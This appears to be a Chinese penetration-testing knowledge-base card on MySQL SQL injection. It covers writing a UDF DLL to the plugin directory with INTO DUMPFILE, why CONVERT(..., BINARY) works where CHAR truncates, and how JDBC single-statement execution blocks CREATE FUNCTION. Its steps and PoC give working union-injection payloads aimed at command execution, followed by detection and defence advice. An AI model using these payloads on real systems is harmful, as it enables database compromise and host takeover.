---
id: web-generic-sqli-mysql-convert-binary-dumpfile-jdbc-single-statement-udf-boundary
title: MySQL 注入点 INTO DUMPFILE 写二进制：CONVERT(0x..., CHAR) 会被截断（原文 84 字节），须用 CONVERT(..., BINARY)；JDBC executeQuery 单语句导致注入点无法 CREATE FUNCTION
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-sqli-dumpfile-convert-binary-udf-jdbc-single-statement-boundary
tags:
- mysql
- sqli
- dumpfile
- udf
- jdbc
- hex
- binary
- privilege-escalation
- java
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1534
  verified_at: '2026-12-22T14:47:36+08:00'
  notes: 已仅凭正文核对（原文 43 处图片引用均指向失效域名、无图可读，卡内未补写图片内容）：@@plugin_dir/@@basedir 获取、CONVERT(0x...,CHAR) 只落盘 84 字节、CONVERT(...,BLOB) 失败、CONVERT(...,BINARY) 成功、JDBC executeQuery 不支持多语句无法 CREATE FUNCTION 均与正文一致；已修正 pre-5.1 路径为原文所述 Windows 目录（原稿误写 @@basedir），并把 84 字节截断成因与截断位置改为明示推断、不超出正文。dedup 排除自身后无 likely_duplicate，与既有 UDF DLL 五通道投递卡（未含 CONVERT 类型坑与 JDBC 单语句边界）不重复。未实跑。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-convert-binary-dumpfile-jdbc-single-statement-udf-boundary/
draft: false
kb_aliases:
- CONVERT(0x..., BINARY) INTO DUMPFILE
- CONVERT CHAR 84 字节
- INTO DUMPFILE 写 DLL 截断
- JDBC executeQuery 多语句 CREATE FUNCTION
- '@@plugin_dir UDF'
- SQL 注入 写 UDF DLL
---

## 一句话结论

MySQL 注入点用 `INTO DUMPFILE` 写 UDF DLL 等二进制文件时，`CONVERT(0x<hex>, CHAR)` 会把二进制当字符处理而截断（原文只落盘 84 字节），`CONVERT(..., BLOB)` 报错，只有 `CONVERT(0x<hex>, BINARY)`（或直接 hex 字面量）能完整写入；同时 JDBC 的 `PreparedStatement.executeQuery()` 不支持多语句，注入点里没法跟 `CREATE FUNCTION ... SONAME` 同时执行，UDF 提权卡在创建函数这一步（目标已有前人创建的 UDF 函数时可直接调用）。

## 原理

- **背景**：JSP 拼接 SQL（`SELECT * from corps where id = <id>`）→ `and 1=2 union select ...` 注入；数据库账号有 FILE 权限时，可用 `INTO DUMPFILE` 把查询结果原样写入服务器文件（不转义、不追加换行，适合写二进制）。
- **定位插件目录**：原文称 MySQL 5.1 以下导入 Windows 目录即可，5.1 起需放插件目录 `@@plugin_dir`（原文写作「mysql<=5.1需要导入到插件目录」，与前句矛盾，应为 5.1 及以上的笔误；原文环境 5.5.27，为 `D:/install/dev/mysql5.5/lib/plugin/`）；用 `select @@plugin_dir` / `select @@basedir` / `show variables like '%plugins%'` 或 union 回显获取。
- **CONVERT(..., CHAR) 的坑**：`union select ..., (CONVERT(0x<UDF hex>, CHAR)) INTO DUMPFILE '.../plugin/udf.dll'` 在作者环境（POST 表单提交 110K hex、数据库客户端直连都试过）落盘只有 84 字节——原文未解释 84 字节截断的成因（卡内推测与 CHAR 按连接字符集转换二进制有关），`DUMPFILE` 写出的 DLL 不完整。
- **绕路也失败**：把 hex 加单引号当字符串写 `udf.txt` 再 `load_file` 回来，结果仍被当 0x 文本/字符串处理（落点被当 text 类型）；想先建表存 blob 也不行（作者环境不支持多语句）。
- **BINARY 成功**：`CONVERT(0x<hex>, BLOB)` 失败，换成 `CONVERT(0x<hex>, BINARY)` 后成功执行并完整写出 DLL（hex 字面量本身即二进制串，也可直接 `SELECT 0x<hex> INTO DUMPFILE`）。
- **CREATE FUNCTION 边界**：原文指出「Mysql Driver 在 pstt.executeQuery() 是不支持多行查询的」——一个 select 无法与 `create function ... soname 'udf.dll'` 同时执行（JDBC 驱动默认 `allowMultiQueries=false`，`executeQuery` 只接受单条语句）；注入点内无法创建 UDF 函数，只能在命令行建好函数后再回注入点调用；原文「如果有前人已经创建 udf 的情况下可以直接利用」。
- **结论**：SQLi → UDF 提权需要注入入口支持堆叠多语句（`allowMultiQueries=true` 等），或目标已有可调用 UDF；否则只能做到「向插件目录写 DLL」这一步。

## 触发条件

- 存在 MySQL 注入点且回显（union）可用，数据库账号有 `FILE` 权限、`secure_file_priv` 允许写插件目录。
- Windows 目标、MySQL 5.1 及以上（DLL 需投递到 `@@plugin_dir`）；插件目录可写。
- 注入点经 JDBC `PreparedStatement.executeQuery()`（单语句）执行——CREATE FUNCTION 受阻的关键环境。
- 已知 UDF DLL 的 hex 内容；GET 长度不够时注入点需接受 POST。

## 利用步骤

1. union 注入回显 `@@plugin_dir` / `@@basedir`，或 `show variables like '%plugins%'`，得到插件目录绝对路径。
2. 将 UDF DLL 转为十六进制字符串（约 110K），因 GET 长度限制改为 POST 表单提交。
3. 用 `CONVERT(0x<hex>, BINARY) INTO DUMPFILE '<plugin_dir>/udf.dll'` 写入（不要用 CHAR，不要用 BLOB），检查落盘文件大小与 DLL 一致。
4. 在注入点尝试 `CREATE FUNCTION ... SONAME 'udf.dll'`：JDBC executeQuery 单语句会失败。
5. 改用能执行多语句的入口（支持堆叠的注入点/数据库客户端/`allowMultiQueries=true`）创建函数；或若目标已有 UDF 函数，直接 `select <func>('whoami')` 调用。

## PoC

```sql
-- 1) 插件目录
http://localhost/SqlInjection/index.jsp?id=1 and 1=2 union select 1,2,3,@@plugin_dir
-- 原文 MySQL 5.5.27：D:/install/dev/mysql5.5/lib/plugin/

-- 2) 失败写法：CHAR 只落盘 84 字节
... union select '','','',(CONVERT(0x<UDF hex>, CHAR)) INTO DUMPFILE 'D:/install/dev/mysql5.5/lib/plugin/udf.dll'

-- 3) 成功写法：BINARY
... union select '','','', CONVERT(0x<UDF hex>, BINARY) INTO DUMPFILE 'D:/install/dev/mysql5.5/lib/plugin/udf.dll'

-- 4) 注入点无法执行（JDBC executeQuery 不支持多语句）；需命令行/其他入口
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'udf.dll';
```

说明：原文在本地演示环境（MySQL 5.5.27）观察到 84 字节截断，未解释成因；未在其他版本复现。

## 变体与关联

- UDF DLL 投递通道汇总（hex 字面量、UNC、longblob 分块、base64 等）：[[pentest-privilege-escalation-mysql-udf-dll-delivery-channels]]
- 已有 UDF 函数时直接复用：[[pentest-privilege-escalation-mysql-udf-reuse-existing-shell-func]]
- 相关 UDF 卡：[[pentest-privilege-escalation-mysql-udf-longblob-table-dynamic-sql-dumpfile-downloader]]、[[pentest-privilege-escalation-mysql-udf-windows-secure-file-priv-basedir-check]]
- 同篇其他手法（均已有卡）：INTO OUTFILE 写启动目录 [[pentest-persistence-mysql-outfile-startup-folder-vbs-admin]]、MOF [[pentest-privilege-escalation-mysql-mof-wbem-nullevt-admin]]、sethc [[pentest-persistence-windows-accessibility-binary-replacement-sethc]]、Java 预编译边界 [[code-analysis-source-audit-java-preparedstatement-misuse-in-like-orderby]]
- 变体：hex 字面量直接 `SELECT 0x<hex> INTO DUMPFILE`（不经 CONVERT）；`UNHEX()` 同效。

## 检测与防御

- 检测：SQL 语句含 `INTO DUMPFILE`、`@@plugin_dir`、`CONVERT(0x`、`CREATE FUNCTION ... SONAME`；插件目录出现非预期 dll；mysql.func 表新增函数。
- 防御：Web 数据库账号最小权限（不给 FILE）；`secure_file_priv` 设为 NULL 或限定目录；插件目录对 MySQL 进程账号不可写；JDBC 保持 `allowMultiQueries=false`（默认）；及时升级/审计自定义 UDF。
